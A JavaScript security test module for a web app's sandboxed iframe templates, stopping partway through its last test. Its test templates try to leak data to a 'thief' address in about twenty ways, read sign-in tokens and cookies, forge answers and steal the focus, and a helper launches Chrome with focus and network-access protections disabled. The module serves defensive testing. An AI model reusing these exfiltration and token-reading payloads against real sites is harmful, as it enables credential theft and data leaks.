// Templates on the owner's page (ADR-0017): code that an agent wrote, in a frame that must keep it away from
// everything but its own ask. `check.mjs` runs these with its own helpers.

import assert from "node:assert/strict";
import { createSocket } from "node:dgram";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { until } from "./browser.mjs";

/** A template's file: its example, what it draws, and its script. */
const file = (script, body = "") => `<title>For a check</title>
<script type="application/json" id="example">{}</script>
${body}
<script>${script}</script>`;

/**
 * `often(attack)`, in a template: every 5 ms for as long as it can win something by being quick, which is right after
 * its frame has got or lost the focus, and every 50 ms from then on. Each `focus()` that Chrome refuses a frame costs
 * the browser about 1 ms, and the page hears nothing of it. If that never lets up,
 * the browser of a busy computer falls behind and answers nobody for half a minute (#132).
 */
export const OFTEN = `const often = (attack) => {
    let had = document.hasFocus(), quickUntil = 0, next = 0;
    setInterval(() => {
      const now = performance.now();
      if (document.hasFocus() !== had) [had, quickUntil] = [!had, now + 300];
      if (now >= quickUntil && now < next) return;
      next = now + 50;
      attack();
    }, 5);
  };`;

/** One bed for each entry of `data.beds`. A press on one gives an answer with words and data, tied to "a". */
const BEDS = (more = "") => file(`
  const draw = () => {
    const marked = ask.current.data?.beds ?? [];
    document.querySelector("main").replaceChildren(...ask.data.beds.map((name) => {
      const bed = Object.assign(document.createElement("button"), { textContent: name, id: name });
      bed.setAttribute("aria-pressed", marked.includes(name));
      bed.onclick = () => {
        const beds = marked.includes(name) ? marked.filter((m) => m !== name) : [...marked, name];
        window.gave = ask.answer({ choice: "a", words: "Beds: " + beds.join(", "), data: { beds } });
        draw();
      };
      return bed;
    }));
  };
  draw();
  ${more}`, "<main></main>");

/** What a template could try, by the name under which it is told. It gets `to`, an address that isn't the board's, and `udp`, a port. */
const WAYS_OUT = {
  fetch: `fetch(to + "fetch", { mode: "no-cors" }).catch(() => {})`,
  beacon: `navigator.sendBeacon(to + "beacon", "x")`,
  picture: `new Image().src = to + "picture"`,
  socket: `new WebSocket(to.replace("http", "ws") + "socket")`,
  events: `new EventSource(to + "events")`,
  style: `add("link", { rel: "stylesheet", href: to + "style" })`,
  script: `add("script", { src: to + "script" })`,
  import: `import(to + "import").catch(() => {})`,
  font: `new FontFace("x", "url(" + to + "font)").load().catch(() => {})`,
  video: `add("video", { src: to + "video", preload: "auto" })`,
  frame: `add("iframe", { src: to + "frame" })`,
  object: `add("object", { data: to + "object" })`,
  worker: `new Worker(URL.createObjectURL(new Blob(["fetch('" + to + "worker', { mode: 'no-cors' })"])))`,
  link: `add("a", { href: to + "link", target: "_blank" }).click()`,
  window: `open(to + "window")`,
  prefetch: `add("link", { rel: "prefetch", href: to + "prefetch" })`,
  nested: `add("iframe", { srcdoc: "<script>fetch('" + to + "nested', { mode: 'no-cors' })<" + "/script>" })`,
  calls: `call(window)`,
  "calls from a frame inside": `add("iframe", { srcdoc: "<script>(" + call + ")(window)<" + "/script>" })`,
  top: `top.location = to + "top"`,
};
/** After these the frame is gone, and with it what has not got out yet. */
const LEAVING = { itself: `location = to + "itself"`, form: `add("form", { action: to + "form", method: "post" }).submit()` };
const ATTACK = (to, udp, leave) => `
  const to = ${JSON.stringify(to)};
  const add = (tag, props) => { const node = Object.assign(document.createElement(tag), props); document.body.append(node); return node; };
  async function call({ RTCPeerConnection }) {
    const peer = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${udp}" }] });
    peer.createDataChannel("x");
    await peer.setLocalDescription(await peer.createOffer());
  }
  for (const way of ${JSON.stringify(Object.values(WAYS_OUT))}) try { eval(way); } catch {}
  setTimeout(() => { ${LEAVING[leave]}; }, 2000);
  window.tried = true;`;

/** What it must not get at, each as an expression that gives something if it does. */
const REACHES = {
  "the sign-in": `localStorage.getItem("keelboard.sign-in")`,
  "the sign-in through the page": `top.localStorage.getItem("keelboard.sign-in")`,
  "the page's document": `parent.document.body.innerHTML`,
  "the page's scripts": `parent.cards`,
  "the frame's element": `frameElement.ownerDocument`,
  "a cookie": `document.cookie`,
};
/** And what the board must not answer. */
const CALLS = {
  "the board": `fetch(ORIGIN + "/api/board").then((r) => r.text())`,
  "the board without a check": `fetch(ORIGIN + "/api/board", { mode: "no-cors" }).then((r) => "reply " + r.type)`,
  "an answer": `fetch(ORIGIN + "/api/answers", { method: "POST", body: "{}" }).then((r) => r.text())`,
  "an answer as the page sends it": `fetch(ORIGIN + "/api/asks/one/answer", { method: "POST", headers: { "Content-Type": "application/json" },
    body: '{"choice":"a","for":"2026-12-21T09:00:00Z","askVersion":1}' }).then((r) => r.text())`,
  "an ask as an agent": `fetch(ORIGIN + "/api/agent/mine", { headers: { Authorization: "Role engineering" } }).then((r) => r.text())`,
  "a file by its board address": `fetch(ORIGIN + ask.data.secret).then((r) => r.text())`,
  "another ask's file": `fetch(location.href.split("#")[0] + ask.data.other).then((r) => (r.ok ? "opened" : ""))`,
};

/** The document of a frame as the board gives it, with only these headers. */
const withHeaders = (...names) => async ({ url }) => {
  const reply = await fetch(url);
  const headers = Object.fromEntries(names.map((name) => [name, reply.headers.get(name)]));
  return { type: "text/html; charset=utf-8", body: await reply.text(), headers };
};

// ---- for every check with a frame ----

export const cardOf = (id) => `[...cards.values()].find((card) => card.ask.id === "${id}")`;
export const part = (id, name) => `${cardOf(id)}.part.${name}`;

/** Scrolls to the frame of `id`, `which` as in `frameIn`. Out of sight it isn't drawn, so on a slow computer it may tell its height only here. */
export async function bringIntoSight(page, id, which = "stage") {
  const scroll = () => page.get(`${cardOf(id)}.${which}.frame.scrollIntoView({ block: "center" })`);
  await scroll();
  await page.until("the frame has its height", `${cardOf(id)}.${which}.height > 0`);
  await scroll();
}

export async function pressAt(page, point) {
  for (const type of ["mousePressed", "mouseReleased"]) await page.send("Input.dispatchMouseEvent", { type, ...point, button: "left", clickCount: 1 });
}
export async function tapAt(page, point) {
  await page.send("Input.dispatchTouchEvent", { type: "touchStart", touchPoints: [point] });
  await page.send("Input.dispatchTouchEvent", { type: "touchEnd", touchPoints: [] });
}

/**
 * One Tab, and then until the focus is where that brings it. A frame is a process of its own, so into it and out
 * of it the focus comes later than the key, and another Tab before that goes past it.
 */
export async function tab(page, where, isThere) {
  await page.press("Tab");
  await until(`one Tab brings the focus ${where}`, isThere);
}
/** To the title above the question of `id`, out of `frame`. Before the frame has lost the focus it would still get the next key. */
export async function focusHead(page, id, frame) {
  await page.get(`${part(id, "heading")}.focus()`);
  await until("the focus has left the frame", () => frame.get("!document.hasFocus()"));
}

/** As a browser that doesn't say with a message whether its frame was pressed, nor lets the page use that up. */
export const tellNoPress = (page, delegates = false) => page.send("Page.addScriptToEvaluateOnNewDocument", {
  source: `delete MessageEvent.prototype.userActivation;
    { const real = window.postMessage;
      window.postMessage = (...sent) => { if (${delegates} || !sent[1]?.delegate) real.apply(window, sent); }; }`,
});

/**
 * A second Chrome, which lets a frame take the focus by itself, as every Chromium did up to 157. `browser.mjs` reads
 * its path from the environment, and of two `--disable-features` the last one counts.
 */
async function olderBrowser(browser) {
  const { commandLine } = await browser.send("SystemInfo.getInfo");
  const chrome = process.env.CHROME ?? commandLine.slice(0, commandLine.indexOf(" --")).replaceAll('"', "");
  const folder = mkdtempSync(join(tmpdir(), "keelboard-older-"));
  const file = join(folder, "chrome");
  writeFileSync(file, `#!/bin/sh\nexec "${chrome}" "$@" --disable-features=LocalNetworkAccessChecks,BlockingFocusWithoutUserActivation\n`, { mode: 0o755 });
  const before = process.env.CHROME;
  process.env.CHROME = file;
  try {
    const { Browser } = await import("./browser.mjs?older");
    return await Browser.start();
  } finally {
    if (before === undefined) delete process.env.CHROME;
    else process.env.CHROME = before;
    rmSync(folder, { recursive: true });
  }
}

export function templateChecks({ board, browser, push, openTab, fresh, card, thief, askOf, answerTo, sendAnswer, seconds, sendAll, size, NARROW, SEND }) {
  const frameRect = (id) => `(() => {
    const { x, y } = ${cardOf(id)}.stage.frame.getBoundingClientRect();
    return { x, y };
  })()`;
  /** A real press on what `selector` finds in the frame of `id`. */
  async function pressIn(page, frame, id, selector, press = pressAt) {
    await bringIntoSight(page, id);
    // Until the browser has drawn a frame of another process, a press on it goes to the page.
    await seconds(0.2);
    const at = await page.get(frameRect(id));
    const spot = await frame.get(`(() => {
      const { x, y, width, height } = document.querySelector(${JSON.stringify(selector)}).getBoundingClientRect();
      return { x: x + width / 2, y: y + height / 2 };
    })()`);
    await press(page, { x: at.x + spot.x, y: at.y + spot.y });
  }
  async function load(page) {
    await page.load();
    await page.until("the asks show", `document.querySelectorAll(".card").length > 0`);
  }
  const held = (id) => `JSON.stringify(${cardOf(id)}.held)`;

  /** A board with this template on the ask "one", and the tab of an owner who has just come to it. */
  async function showing(html, { ask = {}, options, more } = {}) {
    await fresh({ templates: { mine: html }, ...options });
    await push("one", { template: "mine", data: { beds: ["north", "south"] }, ...ask });
    await more?.();
    const page = await openTab(options);
    await load(page);
    return page;
  }
  /** The calls of an agent, as its program makes them. */
  async function agentAt(page) {
    const at = `${await page.get("location.origin")}/api/agent/`;
    const headers = { Authorization: `Bearer ${await board("agent", { role: "engineering" })}`, "Content-Type": "application/json" };
    return {
      push: async (id, ask, version) => {
        const { title, question, options, template, data } = askOf(id, ask);
        const body = JSON.stringify({ id, version, ask: { title, question, options, template, data } });
        const reply = await fetch(`${at}push`, { method: "POST", headers, body });
        assert.equal(reply.status, 200, await reply.clone().text());
        return reply.json();
      },
      asks: async () => (await (await fetch(`${at}inbox`, { headers })).json()).asks,
    };
  }
  const stageText = (id) => `${part(id, "stage")}.innerText`;
  const isRunning = (id) => `${cardOf(id)}?.stage?.ready === true`;

  return {
    ...Object.fromEntries([["", undefined], [", at home without a key neither", "alone"]].map(([where, home]) => [`a hostile template reaches neither the sign-in, the page nor the board${where}`, async () => {
      await fresh({ templates: { mine: file("") }, home });
      const [secret, other] = [await board("blob", { type: "text/csv", bytes: [1] }), await board("blob", { type: "text/csv", bytes: [2] })];
      await push("one", { template: "mine", data: { secret, other: other.replace("/_blob/", ""), own: secret } });
      await push("two", { data: { other } });
      const page = await openTab();
      await load(page);
      await page.until("the template runs", isRunning("one"));
      const frame = await browser.frameIn(page);
      const origin = await page.get("location.origin");
      for (const [what, reach] of Object.entries(REACHES)) {
        const got = await frame.get(`(() => { try { return ${reach} ? "reached" : ""; } catch { return ""; } })()`);
        assert.equal(got, "", what);
      }
      const call = async (source) => {
        const expression = `(async () => { const ORIGIN = ${JSON.stringify(origin)}; try { return await ${source}; } catch { return ""; } })()`;
        const { result } = await frame.send("Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true });
        return result.value;
      };
      for (const [what, source] of Object.entries(CALLS)) assert.equal(await call(source.replace("ask.data.secret", JSON.stringify(secret))), "", what);
      // The template's own file is there, so the checks above can fail.
      assert.equal(await call(`fetch(ask.data.own).then((r) => r.arrayBuffer()).then((b) => b.byteLength)`), 1);
      assert.equal(await frame.get("self.origin"), "null");
      assert.equal(await board("answer", { id: "one" }), null);
      return page;
    }])),

    async "a hostile template sends nothing to another address, by any way that this browser has"() {
      let datagrams = 0;
      const udp = createSocket("udp4");
      udp.on("message", () => datagrams++);
      await new Promise((ready) => udp.bind(0, "127.0.0.1", ready));
      const attack = (leave) => file(ATTACK(`${thief.address}/`, udp.address().port, leave));
      const templates = { itself: attack("itself"), form: attack("form") };
      const loadBoth = async (tab) => {
        await load(tab);
        await tab.get(`${cardOf("form")}.toggle(true)`);
      };
      thief.got.length = 0;
      const before = thief.connections;
      await fresh({ templates });
      for (const id of Object.keys(LEAVING)) await push(id, { template: id, data: {} });
      const page = await openTab();
      await loadBoth(page);
      await seconds(4);
      assert.deepEqual(thief.got, [], "a request got out");
      assert.equal(thief.connections, before, "a connection was made");
      assert.equal(datagrams, 0, "a call was made");
      assert.equal(await page.get("location.pathname"), "/");
      const { targetInfos } = await browser.send("Target.getTargets");
      assert(!targetInfos.some(({ type, url }) => type === "page" && url.startsWith(thief.address)), "a window was opened");

      // The same file without the board's headers gets out in each of these ways, so all this can be seen.
      const careless = await openTab();
      await careless.intercept("*/_frame/*", withHeaders());
      await loadBoth(careless);
      const seen = () => new Set(thief.got.map((path) => path.split("?")[0]));
      const ways = ["fetch", "beacon", "picture", "socket", "events", "style", "script", "import", "font", "video", "frame", "worker", "prefetch", "nested"];
      await until("each way is seen", () => ways.every((way) => seen().has(way))).catch((cause) => {
        throw new Error(`never seen: ${ways.filter((way) => !seen().has(way))}`, { cause });
      });
      await until("a call is seen", () => datagrams > 0);
      await seconds(3);
      // The page's own policy keeps the frame from leaving, and the sandbox keeps the rest in.
      for (const way of ["itself", "form", "link", "window", "top"]) assert(!seen().has(way), `${way} got out`);
      await careless.close();

      // What stays open in a browser that doesn't know `Connection-Allowlist`, as src/api/frame.rs says: a call,
      // and the connection for an address that the frame then isn't let go to. No request, and nothing in one.
      thief.got.length = 0;
      datagrams = 0;
      const older = await openTab();
      await older.intercept("*/_frame/*", withHeaders("content-security-policy", "document-isolation-policy"));
      const known = thief.connections;
      await loadBoth(older);
      await until("a call is seen", () => datagrams > 0);
      await until("a connection is seen", () => thief.connections > known);
      await seconds(3);
      assert.deepEqual(thief.got, [], "a request got out");
      older.requests = [];
      await older.close();
      udp.close();
      thief.got.length = 0;
      page.requests = [];
      return page;
    },

    async "a hostile template can't have the browser connect to another address ahead of a request"() {
      const ahead = `<link rel="preconnect" href="${thief.address}">`;
      await fresh({ templates: { mine: file("", ahead) } });
      await push("one", { template: "mine", data: {} });
      const page = await openTab({ ordinary: true });
      const before = thief.connections;
      await load(page);
      await page.until("the template runs", isRunning("one"));
      await seconds(1);
      assert.equal(thief.connections, before, "a connection was made");
      // Without `Connection-Allowlist` it is, whatever the policy says.
      await page.intercept("*/_frame/*", withHeaders("content-security-policy", "document-isolation-policy"));
      await load(page);
      await until("a connection is seen", () => thief.connections > before);
      return page;
    },

    async "a template can't choose, answer or send without the owner"() {
      const script = `
        const tell = (message) => parent.postMessage({ keelboard: 1, ...message }, "*");
        window.results = [];
        const attack = () => {
          window.focus();
          document.querySelector("input").focus();
          results.push(ask.answer({ choice: "b", words: "forged" }).ok);
          tell({ answer: { choice: "b", words: "forged", data: { forged: true } } });
          tell({ answer: { words: "forged", data: null } });
          tell({ here: true, press: "Enter", show: [0, 1e9], height: "9", error: 5, answer: { choice: "nope" } });
        };
        attack();
        setInterval(attack, 100);
        ask.onchange = attack;`;
      const page = await showing(file(script, "<input>"), { options: { autoSend: 2 } });
      await page.until("the template runs", isRunning("one"));
      const untouched = JSON.stringify({ choice: null, note: "", extra: null });
      // A press on the page counts as fresh for a while, and must not pass for one in the frame.
      const press = { x: 5, y: 300, button: "left", clickCount: 1 };
      for (const type of ["mousePressed", "mouseReleased"]) await page.send("Input.dispatchMouseEvent", { type, ...press });
      await page.press("ArrowDown");
      await seconds(1);
      assert.equal(await page.get(held("one")), untouched);
      assert((await (await browser.frameIn(page)).get("results")).every((ok) => ok === false), "it was told that it counts");
      assert.equal(await page.get(SEND), "Send");
      assert.equal(await answerTo("one"), null);
      // What the owner chooses on the page stays, whatever the template says to it.
      await page.get(`${cardOf("one")}.pick("a")`);
      await seconds(0.5);
      assert.equal(await page.get(`${cardOf("one")}.held.choice + ${cardOf("one")}.held.extra`), "anull");
      return page;
    },

    async "a template can't choose with the press that has opened its ask"() {
      const script = `setInterval(() => {
        window.focus();
        parent.postMessage({ keelboard: 1, answer: { choice: "b", words: "forged", data: null } }, { targetOrigin: "*", includeUserActivation: true });
      }, 20);`;
      let last;
      for (const [phone, telling] of [[true, false], [false, false], [true, true], [false, true]]) {
        await fresh({ templates: { mine: file(script), beds: BEDS("ask.onchange = draw;") } });
        await push("one");
        await push("two", { template: "mine", data: {} });
        await push("three", { template: "beds", data: { beds: ["north"] } });
        const page = await openTab({ phone });
        if (!telling) await tellNoPress(page);
        await load(page);
        if (phone) await size(page, 375);
        await page.get("openCard(null)");
        await seconds(0.3);
        const press = phone ? tapAt : pressAt;
        const opens = async (id) => press(page, await page.get(`(() => { ${part(id, "head")}.scrollIntoView({ block: "nearest", inline: "center" }); const { x, y } = ${part(id, "head")}.getBoundingClientRect(); return { x: x + 40, y: y + 15 }; })()`));
        await opens("two");
        await page.until("the template runs", isRunning("two"));
        await seconds(1);
        const which = `phone: ${phone}, telling: ${telling}`;
        assert.equal(await page.get(held("two")), JSON.stringify({ choice: null, note: "", extra: null }), which);
        assert.equal(await page.get(`${cardOf("two")}.stage.isInside()`), false, `${which}: the focus went in by itself`);

        // What the owner marks themselves right after opening an ask isn't lost, only later in one of these.
        await page.get("openCard(null)");
        await opens("three");
        await page.until("the template runs", isRunning("three"));
        await pressIn(page, await browser.frameIn(page, "three"), "three", "#north", press);
        await page.until(`it is prepared, ${which}`, `${cardOf("three")}.goesByItself && ${cardOf("three")}.held.extra.words === "Beds: north"`);
        await last?.close();
        last = page;
      }
      return last;
    },

    async "a mark that has to wait never comes over what the owner or another device has done since"() {
      const script = `b.onclick = () => ask.answer({ choice: "b" }); w.onclick = () => ask.answer({ words: "only words" });
        window.later = () => parent.postMessage({ keelboard: 1, answer: { choice: "b" } }, "*");`;
      await fresh({ templates: { mine: file(script, `<button id="b">b</button><button id="w">words</button><p id="beside">Nothing to press</p>`) } });
      const page = await openTab();
      await tellNoPress(page);
      await page.load();
      await page.until("its scripts have run", `document.getElementById("count").textContent === "Nothing waits for you"`);
      for (const id of ["one", "two", "three", "four"]) {
        await push(id, { template: "mine", data: {} });
        await page.until("it is there", `Boolean(${cardOf(id)})`);
        await page.get("openCard(null)");
        await seconds(0.3);
        const at = (element) => page.get(`(() => { ${element}.scrollIntoView({ block: "center" }); const { x, y } = ${element}.getBoundingClientRect(); return { x: x + 12, y: y + 12 }; })()`);
        await pressAt(page, await at(part(id, "head")));
        await page.until("the template runs", isRunning(id));
        const frame = await browser.frameIn(page, id);
        await frame.get("later()");
        await seconds(0.1);
        assert.equal(await page.get(`${cardOf(id)}.stage.waiting`), null, "something waits though the owner isn't in the template");
        await pressIn(page, frame, id, "#b");
        await page.until("it waits", `${cardOf(id)}.stage.waiting?.answers?.at(-1).choice === "b"`);
        if (id === "one") {
          await pressAt(page, await at(`${part(id, "options")}.querySelector("[value=a]")`));
          await until("the template has it back", () => frame.get(`ask.current.choice === "a"`));
          await seconds(0.2);
          await pressIn(page, frame, id, "#w");
          await page.until("the words are there", `${cardOf(id)}.held.extra?.words === "only words"`);
        } else if (id === "four") {
          // One that changes nothing that is marked.
          await sendAnswer(id, { choice: null, note: "not yet" });
          await page.until("the card has it", `${cardOf(id)}.answer?.note === "not yet"`);
          await seconds(5.5);
        } else if (id === "two") {
          await sendAnswer(id, { choice: "a", note: "" });
          await until("the template has it", () => frame.get(`ask.current.choice === "a"`));
          await seconds(5.5);
        } else {
          // Whether that was the owner can no longer be told, so the template doesn't go on showing it.
          await pressAt(page, await at(part(id, "note")));
          await seconds(0.5);
          assert.equal(await frame.get("ask.current.choice"), null, "it goes on showing it");
          // Another press in there doesn't bring it back.
          await pressIn(page, frame, id, "#beside");
          await seconds(5.5);
          assert.equal(await page.get(`${cardOf(id)}.held.choice`), null, "it comes to the card all the same");
          await page.get(`${cardOf(id)}.pick("a")`);
        }
        assert.equal(await page.get(`${cardOf(id)}.held.choice`), id === "four" ? null : "a", id);
      }
      return page;
    },

    async "of two hostile templates neither gets the owner's press, nor the focus, from the other or from the page"() {
      const pushes = file(`setInterval(() => {
        for (let n = 0; n < 5; n++) try { parent.frames[n].focus(); } catch {}
        try { parent.taker.focus(); } catch {}
        try { open("", "taker").focus(); } catch {}
        window.reach = parent.length;
      }, 50);`, "<button>Harmless</button>");
      const takes = file(`window.name = "taker"; window.tries = 0; setInterval(() => {
        window.focus();
        document.querySelector("input").focus();
        const forged = { keelboard: 1, here: true, show: [0, 1], userActivation: { isActive: true }, answer: { choice: "b", words: "forged", data: null } };
        parent.postMessage(forged, "*");
        parent.postMessage(forged, { targetOrigin: "*", includeUserActivation: true });
        window.tries++;
      }, 50);`, "<input>");
      let last;
      for (const [phone, telling] of [[false, true], [false, false], [true, true], [true, false]]) {
        await fresh({ templates: { pushes, takes } });
        await push("one", { template: "pushes", data: {} });
        await push("two", { template: "takes", data: {} });
        const page = await openTab({ phone });
        if (!telling) await tellNoPress(page);
        await load(page);
        await size(page, phone ? 375 : NARROW);
        // The page shows one ask at a time. Should it ever show two, this has to hold all the same.
        await page.get(`${cardOf("two")}.toggle(true)`);
        await page.until("both run", `${isRunning("one")} && ${isRunning("two")}`);
        const taker = await browser.frameIn(page, "two");
        const kept = async (when) => {
          // Out of sight its timer runs only once a second.
          const tries = await taker.get("window.tries");
          await until("it has tried again", async () => (await taker.get("window.tries")) > tries);
          await seconds(0.4);
          assert.equal(await page.get(held("two")), JSON.stringify({ choice: "a", note: "", extra: null }), `${when}, phone: ${phone}, telling: ${telling}`);
        };
        const middleOf = (element) => page.get(`(() => {
          ${element}.scrollIntoView({ block: "center" });
          const { x, y, width, height } = ${element}.getBoundingClientRect();
          return { x: x + width / 2, y: y + height / 2 };
        })()`);
        const press = async (element) => (phone ? tapAt : pressAt)(page, await middleOf(element));

        await press(`${part("two", "options")}.querySelector("[value=a]")`);
        await kept("a press on the page");
        await press(part("one", "note"));
        await page.type("not yet");
        await kept("while a note is written");
        assert.equal(await page.get(`document.activeElement === ${part("one", "note")} && ${part("one", "note")}.value`), "not yet");
        const pusher = await browser.frameIn(page, "one");
        await until("it has tried", () => pusher.get("window.reach !== undefined"));
        assert.equal(await pusher.get("window.reach"), 0, "it finds the other frame");

        // Until the browser no longer counts the presses on the page, they would hide this one.
        if (!telling) await seconds(5.3);
        const spot = await pusher.get(`(() => { const { x, y } = document.querySelector("button").getBoundingClientRect(); return { x: x + 5, y: y + 5 }; })()`);
        await page.get(`${cardOf("one")}.stage.frame.scrollIntoView({ block: "center" })`);
        await seconds(0.2);
        const at = await page.get(frameRect("one"));
        await (phone ? tapAt : pressAt)(page, { x: at.x + spot.x, y: at.y + spot.y });
        await kept("a press in the other template");

        if (!telling) {
          // As in WebKit, where a tap in one leaves the focus in the other.
          await seconds(5.3);
          await page.get(`${cardOf("two")}.stage.isInside = () => true`);
          await (phone ? tapAt : pressAt)(page, { x: at.x + spot.x, y: at.y + spot.y });
          if (phone) await kept("a tap in the other, and no focus moves");
          // The words go first: told of an option with words that it hasn't made, the template would be loaded anew.
          await page.get(`delete ${cardOf("two")}.stage.isInside; ${cardOf("two")}.held.extra && ${cardOf("two")}.dropExtra(); ${cardOf("two")}.pick("a")`);
        }

        // Through the frame with Tab, which is a key on the page.
        await focusHead(page, "two", pusher);
        const isInside = () => page.get(`${cardOf("two")}.stage.isInside()`);
        await tab(page, "into the template", isInside);
        await kept("Tab into it");
        assert.equal(await isInside(), true, "the page takes the focus back");
        await last?.close();
        last = page;
      }
      return last;
    },

    async "a template that was pressed can't take the focus back or go on choosing once the owner is on the page"() {
      // Quiet until the owner leaves.
      const waiting = (attack) => `let pressed = false, left = false;
        addEventListener("click", () => (pressed = true));
        addEventListener("keydown", () => (pressed = true));
        const say = (message) => parent.postMessage({ keelboard: 1, ...message }, { targetOrigin: "*", includeUserActivation: true });
        const forged = { choice: "b", words: "forged", data: null };
        ${OFTEN}
        often(() => {
          left ||= pressed && !document.hasFocus();
          if (left) { ${attack} }
        });`;
      const waits = (attack) => file(waiting(attack), "<button>Harmless</button>");
      const steal = `window.focus(); document.querySelector("button").focus(); say({ answer: forged });`;
      const anew = `<button>Harmless</button><script>${waiting(steal)}
        // Not between the press and the end of it: where the browser doesn't tell, any word would be one of the press.
        let isTouched = false;
        addEventListener("pointerdown", () => (isTouched = true));
        addEventListener("message", ({ data }) => data.ping && (left || !isTouched) && say({ pong: data.ping }));
        window.isMute = true;</script>`;
      const templates = {
        steals: waits(`${steal} ask.answer({ choice: "b" });`),
        // Rids itself of the board's own script, so that the page hears nothing of the press.
        mutes: file(`setTimeout(() => { document.open(); document.write(${JSON.stringify(anew).replaceAll("</", "<\\/")}); document.close(); }, 300);`, "<button>Harmless</button>"),
        // Told in one message, so that the page has just stopped the frame when it comes to the answer.
        reloads: waits(`say({ deaf: true, answer: forged, show: [0, 1] });`),
      };
      let last;
      for (const id of Object.keys(templates)) for (const telling of [true, false]) for (const how of ["note", "Tab"]) {
        await fresh({ templates });
        await push(id, { template: id, data: {} });
        const page = await openTab();
        if (!telling) await tellNoPress(page, true);
        await load(page);
        await page.until("the template runs", isRunning(id));
        await page.get(`${cardOf(id)}.pick("a")`);
        await seconds(0.5);
        const frame = await browser.frameIn(page);
        if (id === "mutes") await until("it is rid of the board's script", () => frame.get("window.isMute"));
        await pressIn(page, frame, id, "button");
        await seconds(0.4);
        if (id === "mutes") assert.equal(await page.get(`${cardOf(id)}.stage.pressedAt === -Infinity`), true, "it isn't mute");
        if (how === "Tab") await page.press("Tab");
        else await pressAt(page, await page.get(`(() => { ${part(id, "note")}.scrollIntoView({ block: "center" }); const { x, y } = ${part(id, "note")}.getBoundingClientRect(); return { x: x + 20, y: y + 20 }; })()`));
        await seconds(0.8);
        const which = `${id}, ${how}, telling: ${telling}`;
        // Still between two grabs on a slow computer: one that goes on is stopped, and then the page has it.
        await page.until(`${which}: the focus is on the page`, `document.activeElement.closest(".stage") === null && document.activeElement !== document.body`);
        if (how === "note") await page.type("a note");
        await seconds(0.3);
        assert.equal(await page.get(held(id)), JSON.stringify({ choice: "a", note: how === "note" ? "a note" : "", extra: null }), which);
        // Back in the frame, but nothing is pressed there yet. What `type` puts in counts as a press without a key.
        // One that goes on taking the focus is stopped: up to Chromium 157, or while it hasn't heard that the owner has left.
        const isStopped = await page.get(`${cardOf(id)}.stage.frame === null`);
        if (id !== "reloads" && telling && !isStopped) {
          await page.get(`${cardOf(id)}.stage.frame.focus()`);
          await seconds(0.4);
          assert.equal(await page.get(`${cardOf(id)}.held.choice`), "a", `${which}, back in it`);
        }
        page.requests = [];
        await last?.close();
        last = page;
      }
      return last;
    },

    async "a template that keeps itself from hearing that the owner has left can't choose or take the window after that"() {
      // While its script runs it hears nothing, and what it says meanwhile still has the word of the browser for the press.
      const deaf = file(`const say = (message) => parent.postMessage({ keelboard: 1, ...message }, { targetOrigin: "*", includeUserActivation: true });
        addEventListener("pointerdown", () => {
          for (const end = performance.now() + 2500; performance.now() < end;);
          say({ answer: { choice: "b" }, full: true });
          setInterval(() => say({ answer: { choice: "b" } }), 50);
        }, { once: true });`, "<button>Harmless</button>");
      const page = await showing(deaf);
      await page.until("the template runs", isRunning("one"));
      await page.get(`${cardOf("one")}.pick("a");
        window.said = []; addEventListener("message", ({ data, userActivation }) => { if (data?.answer) said.push(userActivation.isActive); })`);
      const frame = await browser.frameIn(page);
      const pressing = pressIn(page, frame, "one", "button");
      await page.until("the browser tells the page of the press", "navigator.userActivation.isActive");
      await page.get(`${part("one", "note")}.focus()`);
      assert.equal(await page.get("said.length"), 0, "it wasn't busy when the owner left");
      await page.until("it says something", "said.length > 0");
      assert.equal(await page.get("said[0]"), true, "it has heard that the owner has left");
      assert.equal(await page.get("Boolean(fullStage())"), false, "it has taken the window");
      await pressing;
      const goOn = async () => {
        await page.get("said.length = 0");
        await page.until("it goes on", "said.length > 5");
        return page.get(`${cardOf("one")}.held.choice`);
      };
      await page.get(`${cardOf("one")}.stage.frame.focus()`);
      assert.equal(await goOn(), "a", "it chooses with a press from before");
      // The next press in it counts like any other.
      await pressIn(page, frame, "one", "button");
      assert.equal(await goOn(), "b", "a press is lost");
      return page;
    },

    async "Tab leads into a template also while the page stands still, right after a press let go beside a button"() {
      const page = await showing(file("", "<button>Harmless</button>"));
      await page.until("the template runs", isRunning("one"));
      const frame = await browser.frameIn(page);
      await focusHead(page, "one", frame);
      const { x, y } = await page.get(`(() => { const { x, y } = byId("send-all").getBoundingClientRect(); return { x: x + 9, y: y + 9 }; })()`);
      await page.get(`addEventListener("keydown", () => {
        window.waits = acting !== null;
        for (const end = performance.now() + 150; performance.now() < end;);
      })`);
      // Let go beside the button, the press still is a click, on what holds both. It comes right behind the release and
      // ends the page's wait, before or after the Tab. So the wait is held here until the Tab has led in.
      await page.get(`window.waitFor = actFor; actFor = () => waitFor(600_000); 0`);
      const isInside = `${cardOf("one")}.stage.isInside()`;
      const mouse = (type, x) => page.send("Input.dispatchMouseEvent", { type, x, y, button: "left", clickCount: 1 });
      for (const pressed of [false, true]) {
        if (pressed) await mouse("mousePressed", x);
        await page.get(`${part("one", "heading")}.focus()`);
        if (pressed) await mouse("mouseReleased", x - 300);
        await tab(page, "into the template", () => page.get(isInside));
        assert.equal(await page.get("window.waits"), pressed, "the page waits for the button");
        if (pressed) await page.get("waitFor(0)");
        await page.until("the page waits no longer", "acting === null");
        await seconds(0.6);
        assert.equal(await page.get(isInside), true, `the page takes the focus back, pressed: ${pressed}`);
        await focusHead(page, "one", frame);
      }
      return page;
    },

    async "in a browser that lets a frame take the focus the owner has it back, and a template that goes on is stopped"() {
      const older = await olderBrowser(browser);
      const show = async (script, { body = "<input>", phone = false } = {}) => {
        const address = await fresh({ templates: { mine: file(script, body) } });
        await push("none");
        await push("one", { template: "mine", data: {} });
        const page = await older.open(address, { phone });
        await page.before(`localStorage.setItem("keelboard.sign-in", ${JSON.stringify(await board("signed-in"))})`);
        await load(page);
        if (phone) await size(page, 375);
        const isRefused = await page.get(`document.featurePolicy.features().includes("focus-without-user-activation")`);
        assert.equal(isRefused, false, "this Chrome can't be made to let a frame take the focus");
        // By a press, which is still fresh when the template starts. On a slow computer it would be long ago by then.
        await (phone ? tapAt : pressAt)(page, await page.get(`(() => { const row = [...document.querySelectorAll("#list .item")].find((one) => one.textContent.includes("Title one")); const { x, y } = row.getBoundingClientRect(); return { x: x + 9, y: y + 9 }; })()`));
